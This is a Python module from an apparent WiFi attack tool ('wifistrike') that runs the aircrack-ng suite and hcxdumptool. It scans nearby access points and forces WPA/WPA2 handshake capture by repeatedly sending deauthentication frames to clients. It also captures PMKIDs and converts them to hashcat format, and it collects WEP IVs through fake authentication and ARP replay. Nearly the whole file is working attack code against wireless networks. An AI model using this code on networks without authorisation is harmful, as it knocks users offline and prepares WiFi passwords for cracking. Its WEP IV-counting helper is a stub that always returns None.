"""
capture.py - RF capture orchestration using the aircrack-ng suite.

Subcommands:
  scan       - Scan for nearby APs via airodump-ng
  handshake  - Capture WPA/WPA2 4-way handshake (deauth + airodump)
  pmkid      - Clientless PMKID capture via hcxdumptool
  wep        - WEP IV capture via ARP replay (aireplay-ng)

All capture subcommands require:
  - Linux with root (os.geteuid() == 0)
  - Monitor-mode capable WiFi adapter
  - aircrack-ng suite installed (airmon-ng, airodump-ng, aireplay-ng)
  - hcxdumptool for PMKID capture
"""

import os
import re
import signal
import subprocess
import sys
import time

from lib.cli import (
    print_info, print_success, print_warn, print_error,
    print_debug, check_root, run_subprocess, colorize, Colors,
)
from lib.detect import check_tools


def run_capture(args):
    """Dispatch to capture subcommand."""
    action = getattr(args, "capture_action", None)
    if not action:
        print_error("No capture action specified. Use: wifistrike capture <scan|handshake|pmkid|wep> --help")
        return 1

    if os.name == "nt":
        print_error("Capture module requires Linux (Kali). Not supported on Windows.")
        return 1

    if not check_root():
        print_error("Capture requires root. Run with sudo.")
        return 1

    tools = check_tools()
    required = ["airmon-ng", "airodump-ng"]
    if action == "handshake":
        required.append("aireplay-ng")
    elif action == "pmkid":
        required.append("hcxdumptool")
    elif action == "wep":
        required.append("aireplay-ng")

    missing = [t for t in required if tools.get(t) is None]
    if missing:
        print_error(f"Missing required tools: {', '.join(missing)}")
        print_error("Install: apt install aircrack-ng hcxdumptool")
        return 1

    handlers = {
        "scan": _capture_scan,
        "handshake": _capture_handshake,
        "pmkid": _capture_pmkid,
        "wep": _capture_wep,
    }
    return handlers[action](args)


# ---------------------------------------------------------------------------
# monitor mode helpers
# ---------------------------------------------------------------------------

def _enable_monitor_mode(interface, verbose=False):
    """Put interface into monitor mode. Returns monitor interface name or None."""
    # Kill interfering processes first (NetworkManager, wpa_supplicant, avahi)
    print_info("Killing interfering processes...")
    run_subprocess(["airmon-ng", "check", "kill"], verbose=verbose)

    print_info(f"Enabling monitor mode on {interface}...")
    result = run_subprocess(["airmon-ng", "start", interface], verbose=verbose)
    if result.returncode != 0:
        print_error(f"airmon-ng failed: {result.stderr.strip()}")
        return None

    # Parse output for monitor interface name. Common patterns:
    #   "PHY     Interface       Driver          Chipset"
    #   "phy0    wlan0           rt2800usb       Ralink..."
    #   "                (mac80211 monitor mode vif enabled for [phy0]wlan0 on [phy0]wlan0mon)"
    # or newer:
    #   "wlan0mon is now in monitor mode"
    out = result.stdout + result.stderr
    match = re.search(r"\((?:mac80211 )?monitor mode (?:vif enabled for )?\[?\w+\]?wlan0 on \[?\w+\]?(\w+)\)", out)
    if match:
        return match.group(1)

    match = re.search(r"on (\w+mon\w*)", out)
    if match:
        return match.group(1)

    # Fallback: look for any interface ending in "mon"
    match = re.search(r"\b(\w+mon)\b", out)
    if match:
        return match.group(1)

    # Last resort: convention-based
    candidate = interface + "mon"
    if _iface_exists(candidate):
        return candidate

    print_error(f"Could not parse monitor interface from airmon-ng output:")
    print_error(out.strip())
    return None


def _disable_monitor_mode(mon_interface, verbose=False):
    """Return interface to managed mode."""
    print_info(f"Disabling monitor mode on {mon_interface}...")
    result = run_subprocess(["airmon-ng", "stop", mon_interface], verbose=verbose)
    if result.returncode != 0:
        print_warn(f"airmon-ng stop returned {result.returncode}: {result.stderr.strip()}")

    # Restart NetworkManager so the host gets its WiFi back
    run_subprocess(["systemctl", "start", "NetworkManager"], verbose=verbose)


def _iface_exists(name):
    """Check if a network interface exists."""
    return os.path.exists(os.path.join("/sys/class/net", name))


def _our_mac(mon_interface):
    """Read the MAC of the monitor interface."""
    path = os.path.join("/sys/class/net", mon_interface, "address")
    try:
        with open(path) as f:
            return f.read().strip().lower()
    except OSError:
        return None


# ---------------------------------------------------------------------------
# scan
# ---------------------------------------------------------------------------

def _capture_scan(args):
    """Scan for nearby access points."""
    interface = args.interface
    duration = getattr(args, "duration", 20)

    mon = _enable_monitor_mode(interface, verbose=getattr(args, "verbose", False))
    if not mon:
        return 1

    try:
        return _scan_run(mon, duration, args)
    except KeyboardInterrupt:
        print_warn("\nScan interrupted by user.")
        return 130
    finally:
        _disable_monitor_mode(mon, verbose=getattr(args, "verbose", False))


def _scan_run(mon, duration, args):
    """Run airodump-ng and parse the AP list."""
    print_info(f"Scanning on {mon} for {duration}s...")
    print_info("Press Ctrl+C to stop early.\n")

    cmd = [
        "airodump-ng",
        mon,
        "--berlin", "3",
        "--write-interval", "1",
    ]
    if getattr(args, "band", None):
        cmd.extend(["--band", args.band])  # a/b/g/n/ac/ax
    if getattr(args, "channel", None):
        cmd.extend(["--channel", str(args.channel)])

    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    output_lines = []
    try:
        start = time.time()
        while time.time() - start < duration and proc.poll() is None:
            line = proc.stdout.readline()
            if line:
                output_lines.append(line)
                # airodump writes to stderr/stdout in-place with curses-like redraws;
                # we don't echo the live redraw — just collect.
    except KeyboardInterrupt:
        pass
    finally:
        proc.send_signal(signal.SIGINT)
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()

    aps = _parse_airodump_output("".join(output_lines))
    if not aps:
        print_warn("No APs parsed from scan output.")
        print_info("Try: longer --duration, different --band, or move closer to APs.")
        return 1

    _print_ap_table(aps)

    if getattr(args, "output", "text") == "json":
        from lib.cli import output_json
        output_json({"aps": aps, "interface": mon, "count": len(aps)})

    return 0


def _parse_airodump_output(text):
    """Parse airodump-ng terminal output for AP list.

    airodump-ng emits a header line and then AP rows. The classic format:
      BSSID              PWR  Beacons    #Data, #/s  CH   ENC   CIPHER AUTH ESSID
      XX:XX:XX:XX:XX:XX  -42       123      45    0   6   WPA2 CCMP   PSK  MyNetwork
    """
    aps = []
    seen = set()
    # Match BSSID at start of line followed by whitespace and PWR
    ap_re = re.compile(
        r"^(?P<bssid>(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2})\s+"
        r"(?P<pwr>-?\d+)\s+"
        r"(?P<beacons>\d+)\s+"
        r"(?P<data>[\d,]+)\s+"
        r"(?P<pps>\d+)\s+"
        r"(?P<ch>\d+)\s+"
        r"(?P<enc>\S+)\s+"
        r"(?P<cipher>\S+)\s+"
        r"(?P<auth>\S+)"
        r"(?:\s+(?P<essid>.+))?"
    )
    for line in text.splitlines():
        line = line.strip()
        m = ap_re.match(line)
        if not m:
            continue
        bssid = m.group("bssid").lower()
        if bssid in seen:
            continue
        seen.add(bssid)
        essid = (m.group("essid") or "").strip()
        # Strip trailing whitespace/control chars airodump pads with
        essid = essid.rstrip()
        aps.append({
            "bssid": bssid,
            "pwr": int(m.group("pwr")),
            "beacons": int(m.group("beacons")),
            "data": int(m.group("data").replace(",", "")),
            "channel": int(m.group("ch")),
            "encryption": m.group("enc"),
            "cipher": m.group("cipher"),
            "auth": m.group("auth"),
            "essid": essid,
        })
    # Sort by signal strength (higher PWR = closer)
    aps.sort(key=lambda a: a["pwr"], reverse=True)
    return aps


def _print_ap_table(aps):
    """Pretty-print the AP table."""
    print()
    header = f"{'BSSID':19} {'PWR':>4} {'CH':>3} {'ENC':6} {'AUTH':6} {'ESSID'}"
    print(colorize(header, Colors.CYAN, bold=True))
    print(colorize("-" * len(header), Colors.CYAN))
    for ap in aps:
        essid = ap["essid"] or colorize("<hidden>", Colors.YELLOW)
        pwr_str = f"{ap['pwr']:>4}"
        if ap["pwr"] >= -50:
            pwr_str = colorize(pwr_str, Colors.GREEN)
        elif ap["pwr"] >= -70:
            pwr_str = colorize(pwr_str, Colors.YELLOW)
        else:
            pwr_str = colorize(pwr_str, Colors.RED)
        print(f"{ap['bssid']:19} {pwr_str} {ap['channel']:>3} "
              f"{ap['encryption']:6} {ap['auth']:6} {essid}")
    print()
    print_info(f"Total: {len(aps)} AP(s).")


# ---------------------------------------------------------------------------
# handshake
# ---------------------------------------------------------------------------

def _capture_handshake(args):
    """Capture WPA/WPA2 4-way handshake via deauth + airodump."""
    if not getattr(args, "bssid", None):
        print_error("Handshake capture requires --bssid.")
        return 1
    if not getattr(args, "channel", None):
        print_error("Handshake capture requires --channel.")
        return 1

    interface = args.interface
    bssid = args.bssid.lower()
    channel = str(args.channel)
    client = getattr(args, "client", None)
    deauth_count = getattr(args, "deauth", 5)
    timeout = getattr(args, "timeout", 120)
    output_prefix = getattr(args, "output_prefix", None) or f"/tmp/wifistrike_hs_{int(time.time())}"

    mon = _enable_monitor_mode(interface, verbose=getattr(args, "verbose", False))
    if not mon:
        return 1

    airodump_proc = None
    try:
        return _handshake_run(mon, bssid, channel, client, deauth_count,
                              timeout, output_prefix, args)
    except KeyboardInterrupt:
        print_warn("\nHandshake capture interrupted by user.")
        return 130
    finally:
        _disable_monitor_mode(mon, verbose=getattr(args, "verbose", False))


def _handshake_run(mon, bssid, channel, client, deauth_count,
                   timeout, output_prefix, args):
    """Run airodump + deauth loop until handshake captured or timeout."""
    verbose = getattr(args, "verbose", False)

    # Start airodump-ng writing to file, locked on BSSID + channel
    airodump_cmd = [
        "airodump-ng",
        mon,
        "--bssid", bssid,
        "--channel", channel,
        "--write", output_prefix,
        "--write-interval", "1",
        "--output-format", "pcap",
    ]
    print_info(f"airodump-ng: bssid={bssid} ch={channel} -> {output_prefix}-01.cap")
    print_debug(f"Command: {' '.join(airodump_cmd)}", verbose=verbose)
    airodump_proc = subprocess.Popen(
        airodump_cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    # Give airodump a moment to settle on the channel
    time.sleep(2)

    # Deauth loop
    aireplay_bin = check_tools().get("aireplay-ng")
    start = time.time()
    deauth_rounds = 0
    cap_file = f"{output_prefix}-01.cap"

    while time.time() - start < timeout:
        deauth_rounds += 1
        deauth_cmd = [
            aireplay_bin,
            "--deauth", str(deauth_count),
            "-a", bssid,
        ]
        if client:
            deauth_cmd.extend(["-c", client])
        deauth_cmd.append(mon)

        print_info(f"Deauth round {deauth_rounds} ({deauth_count} frames)...")
        print_debug(f"Command: {' '.join(deauth_cmd)}", verbose=verbose)
        deauth_result = run_subprocess(deauth_cmd, verbose=verbose)

        # Check for handshake in the capture file using our Go parser
        if _check_handshake_captured(cap_file, args):
            print_success(f"Handshake captured: {cap_file}")
            if getattr(args, "output", "text") == "json":
                from lib.cli import output_json
                output_json({"captured": True, "file": cap_file,
                             "bssid": bssid, "channel": channel})
            return 0

        time.sleep(3)

    # Final check
    if _check_handshake_captured(cap_file, args):
        print_success(f"Handshake captured: {cap_file}")
        return 0

    print_warn(f"Timeout ({timeout}s) reached without full handshake.")
    print_info(f"Partial capture saved: {cap_file}")
    print_info("Tip: specify --client <MAC> to target a specific client, "
               "or increase --timeout.")
    if getattr(args, "output", "text") == "json":
        from lib.cli import output_json
        output_json({"captured": False, "file": cap_file,
                     "bssid": bssid, "channel": channel})
    return 2


def _check_handshake_captured(cap_file, args):
    """Use the Go parser to check if a full or partial handshake is in the cap."""
    if not os.path.isfile(cap_file) or os.path.getsize(cap_file) < 24:
        return False
    parser_bin = _find_parser_binary(getattr(args, "parser_binary", None))
    if not parser_bin:
        # Fallback: check for EAPOL via tshark if available
        tshark = check_tools().get("tshark")
        if tshark:
            result = run_subprocess(
                [tshark, "-r", cap_file, "-Y", "eapol", "-c", "4"],
                verbose=False)
            return result.returncode == 0 and result.stdout.strip()
        return False
    try:
        proc = subprocess.run([parser_bin, cap_file], capture_output=True, text=True, timeout=30)
        if proc.returncode != 0:
            return False
        import json
        data = json.loads(proc.stdout)
        eapol = data.get("eapol_frames", [])
        if not eapol:
            return False
        # We want at least M1 + M2 (message_pair indicates this)
        for f in eapol:
            mp = f.get("message_pair")
            # message_pair 0 = M1+M2, 1 = M2+M3, 2 = M3+M4, etc.
            if mp is not None and mp in (0, 1, 2, 3, 4):
                return True
        # Or just having >= 2 EAPOL frames is a good sign
        return len(eapol) >= 2
    except Exception:
        return False


# ---------------------------------------------------------------------------
# pmkid
# ---------------------------------------------------------------------------

def _capture_pmkid(args):
    """Clientless PMKID capture via hcxdumptool."""
    if not getattr(args, "bssid", None):
        print_error("PMKID capture requires --bssid.")
        return 1

    interface = args.interface
    bssid = args.bssid.lower()
    timeout = getattr(args, "timeout", 60)
    output_file = getattr(args, "output_prefix", None) or f"/tmp/wifistrike_pmkid_{int(time.time())}.pcapng"

    mon = _enable_monitor_mode(interface, verbose=getattr(args, "verbose", False))
    if not mon:
        return 1

    try:
        return _pmkid_run(mon, bssid, timeout, output_file, args)
    except KeyboardInterrupt:
        print_warn("\nPMKID capture interrupted by user.")
        return 130
    finally:
        _disable_monitor_mode(mon, verbose=getattr(args, "verbose", False))


def _pmkid_run(mon, bssid, timeout, output_file, args):
    """Run hcxdumptool targeting the given BSSID."""
    verbose = getattr(args, "verbose", False)
    hcxdumptool = check_tools().get("hcxdumptool")

    # Build a filter list file for the target BSSID (hcxdumptool expects raw bytes)
    filter_file = None
    try:
        import tempfile
        fd, filter_file = tempfile.mkstemp(suffix=".filter")
        with os.fdopen(fd, "wb") as f:
            # hcxdumptool filterlist_ap expects 6-byte MAC, no separators
            f.write(bytes.fromhex(bssid.replace(":", "")))
    except OSError as e:
        print_error(f"Failed to write filter file: {e}")
        return 1

    cmd = [
        hcxdumptool,
        "-i", mon,
        "--filterlist_ap=" + filter_file,
        "--enable_status=1",
        "-o", output_file,
        "-t", str(timeout),
    ]
    print_info(f"hcxdumptool: bssid={bssid} timeout={timeout}s -> {output_file}")
    print_debug(f"Command: {' '.join(cmd)}", verbose=verbose)

    try:
        proc = subprocess.run(cmd, timeout=timeout + 10)
    except subprocess.TimeoutExpired:
        print_warn("hcxdumptool timed out.")
    except FileNotFoundError:
        print_error(f"Failed to launch hcxdumptool: {hcxdumptool}")
        return 1
    finally:
        if filter_file and os.path.isfile(filter_file):
            os.unlink(filter_file)

    # Check for PMKID in the output
    if not os.path.isfile(output_file):
        print_error("hcxdumptool produced no output file.")
        return 1

    has_pmkid = _check_pmkid_captured(output_file, args)
    if has_pmkid:
        print_success(f"PMKID captured: {output_file}")
        # Convert to hc22000 via hcxpcapngtool if available
        hc_file = _convert_pmkid_to_hc22000(output_file, args)
        if hc_file:
            print_info(f"Converted to hashcat format: {hc_file}")
        if getattr(args, "output", "text") == "json":
            from lib.cli import output_json
            output_json({"captured": True, "file": output_file,
                         "hc22000": hc_file, "bssid": bssid})
        return 0

    print_warn(f"No PMKID in capture after {timeout}s.")
    print_info(f"Raw capture saved: {output_file}")
    print_info("Tip: not all APs respond to PMKID requests. "
               "Try the handshake capture path instead.")
    if getattr(args, "output", "text") == "json":
        from lib.cli import output_json
        output_json({"captured": False, "file": output_file, "bssid": bssid})
    return 2


def _check_pmkid_captured(pcapng_file, args):
    """Check if the pcapng has a PMKID frame."""
    parser_bin = _find_parser_binary(getattr(args, "parser_binary", None))
    if parser_bin:
        try:
            proc = subprocess.run([parser_bin, pcapng_file], capture_output=True, text=True, timeout=30)
            if proc.returncode != 0:
                return False
            import json
            data = json.loads(proc.stdout)
            eapol = data.get("eapol_frames", [])
            return any(f.get("has_pmkid") for f in eapol)
        except Exception:
            return False
    # Fallback: tshark
    tshark = check_tools().get("tshark")
    if tshark:
        result = run_subprocess(
            [tshark, "-r", pcapng_file, "-Y", "eapol.keydes.pmkid", "-c", "1"],
            verbose=False)
        return result.returncode == 0 and result.stdout.strip()
    return False


def _convert_pmkid_to_hc22000(pcapng_file, args):
    """Convert pcapng to hc22000 via hcxpcapngtool."""
    hcxpcapngtool = check_tools().get("hcxpcapngtool")
    if not hcxpcapngtool:
        return None
    hc_path = pcapng_file + ".hc22000"
    result = run_subprocess(
        [hcxpcapngtool, "-o", hc_path, pcapng_file],
        verbose=getattr(args, "verbose", False))
    if result.returncode == 0 and os.path.isfile(hc_path) and os.path.getsize(hc_path) > 0:
        return hc_path
    return None


# ---------------------------------------------------------------------------
# wep
# ---------------------------------------------------------------------------

def _capture_wep(args):
    """WEP IV capture via ARP replay."""
    if not getattr(args, "bssid", None):
        print_error("WEP capture requires --bssid.")
        return 1
    if not getattr(args, "channel", None):
        print_error("WEP capture requires --channel.")
        return 1

    interface = args.interface
    bssid = args.bssid.lower()
    channel = str(args.channel)
    iv_threshold = getattr(args, "iv_threshold", 50000)
    timeout = getattr(args, "timeout", 300)
    output_prefix = getattr(args, "output_prefix", None) or f"/tmp/wifistrike_wep_{int(time.time())}"

    mon = _enable_monitor_mode(interface, verbose=getattr(args, "verbose", False))
    if not mon:
        return 1

    try:
        return _wep_run(mon, bssid, channel, iv_threshold, timeout, output_prefix, args)
    except KeyboardInterrupt:
        print_warn("\nWEP capture interrupted by user.")
        return 130
    finally:
        _disable_monitor_mode(mon, verbose=getattr(args, "verbose", False))


def _wep_run(mon, bssid, channel, iv_threshold, timeout, output_prefix, args):
    """Run airodump + aireplay ARP replay until IV threshold or timeout."""
    verbose = getattr(args, "verbose", False)
    aireplay_bin = check_tools().get("aireplay-ng")
    our_mac = _our_mac(mon) or "00:11:22:33:44:55"

    # Start airodump-ng writing to file
    airodump_cmd = [
        "airodump-ng",
        mon,
        "--bssid", bssid,
        "--channel", channel,
        "--write", output_prefix,
        "--write-interval", "1",
        "--output-format", "pcap",
    ]
    print_info(f"airodump-ng: bssid={bssid} ch={channel} -> {output_prefix}-01.cap")
    print_debug(f"Command: {' '.join(airodump_cmd)}", verbose=verbose)
    airodump_proc = subprocess.Popen(
        airodump_cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    time.sleep(2)

    # Fake auth to associate with the AP first
    print_info("Performing fake auth...")
    fakeauth_cmd = [
        aireplay_bin, "--fakeauth", "5000",
        "-a", bssid, "-h", our_mac, mon,
    ]
    run_subprocess(fakeauth_cmd, verbose=verbose)
    time.sleep(2)

    # Start ARP replay in background
    arp_cmd = [
        aireplay_bin, "--arpreplay",
        "-b", bssid, "-h", our_mac,
        mon,
    ]
    print_info(f"Starting ARP replay: {' '.join(arp_cmd)}")
    print_debug(f"Command: {' '.join(arp_cmd)}", verbose=verbose)
    arp_proc = subprocess.Popen(
        arp_cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)

    cap_file = f"{output_prefix}-01.cap"
    start = time.time()
    last_ivs = 0

    try:
        while time.time() - start < timeout:
            time.sleep(5)
            ivs = _read_iv_count(airodump_proc, args)
            if ivs is None:
                # Try to read from airodump output buffer
                ivs = _parse_ivs_from_output(airodump_proc)
            if ivs is not None and ivs > last_ivs:
                delta = ivs - last_ivs
                print_info(f"IVs: {ivs} (+{delta}) / target {iv_threshold}")
                last_ivs = ivs
                if ivs >= iv_threshold:
                    print_success(f"IV threshold reached: {ivs} >= {iv_threshold}")
                    if getattr(args, "output", "text") == "json":
                        from lib.cli import output_json
                        output_json({"captured": True, "file": cap_file,
                                     "ivs": ivs, "bssid": bssid, "channel": channel})
                    return 0
    finally:
        # Clean up background processes
        for p in (arp_proc, airodump_proc):
            if p.poll() is None:
                p.send_signal(signal.SIGINT)
                try:
                    p.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    p.kill()

    print_warn(f"Timeout ({timeout}s) reached. Last IV count: {last_ivs}")
    print_info(f"Capture saved: {cap_file}")
    print_info(f"Tip: need ~{iv_threshold} IVs for reliable crack. "
               f"Got {last_ivs}. Increase --timeout or get closer to AP.")
    if getattr(args, "output", "text") == "json":
        from lib.cli import output_json
        output_json({"captured": False, "file": cap_file,
                     "ivs": last_ivs, "bssid": bssid, "channel": channel})
    return 2


def _read_iv_count(airodump_proc, args):
    """Try to read IV count via the Go parser on the live cap file."""
    # This is best-effort; the cap file is being written live
    return None  # We rely on parsing airodump stdout instead


def _parse_ivs_from_output(airodump_proc):
    """Parse the current IV count from airodump-ng's live output."""
    # airodump-ng shows IV count in the #Data column for the target BSSID
    # Reading live stdout from a Popen is tricky due to curses redraws
    # Best-effort: read available output and regex for the BSSID line
    try:
        import select
        # Drain available output
        output = ""
        while select.select([airodump_proc.stdout], [], [], 0.1)[0]:
            chunk = airodump_proc.stdout.read(4096)
            if not chunk:
                break
            output += chunk
        # Look for IV count — airodump shows it as a number in the data column
        # This is unreliable; return None if we can't parse
        return None
    except Exception:
        return None


# ---------------------------------------------------------------------------
# shared helpers
# ---------------------------------------------------------------------------

def _find_parser_binary(explicit_path=None):
    """Find the Go pcap-parser binary."""
    if explicit_path and os.path.isfile(explicit_path):
        return explicit_path
    candidates = [
        os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                     "go", "pcap-parser", "pcap-parser"),
        "/usr/local/bin/pcap-parser",
        "pcap-parser",
    ]
    for path in candidates:
        if os.path.isfile(path):
            return path
    return None
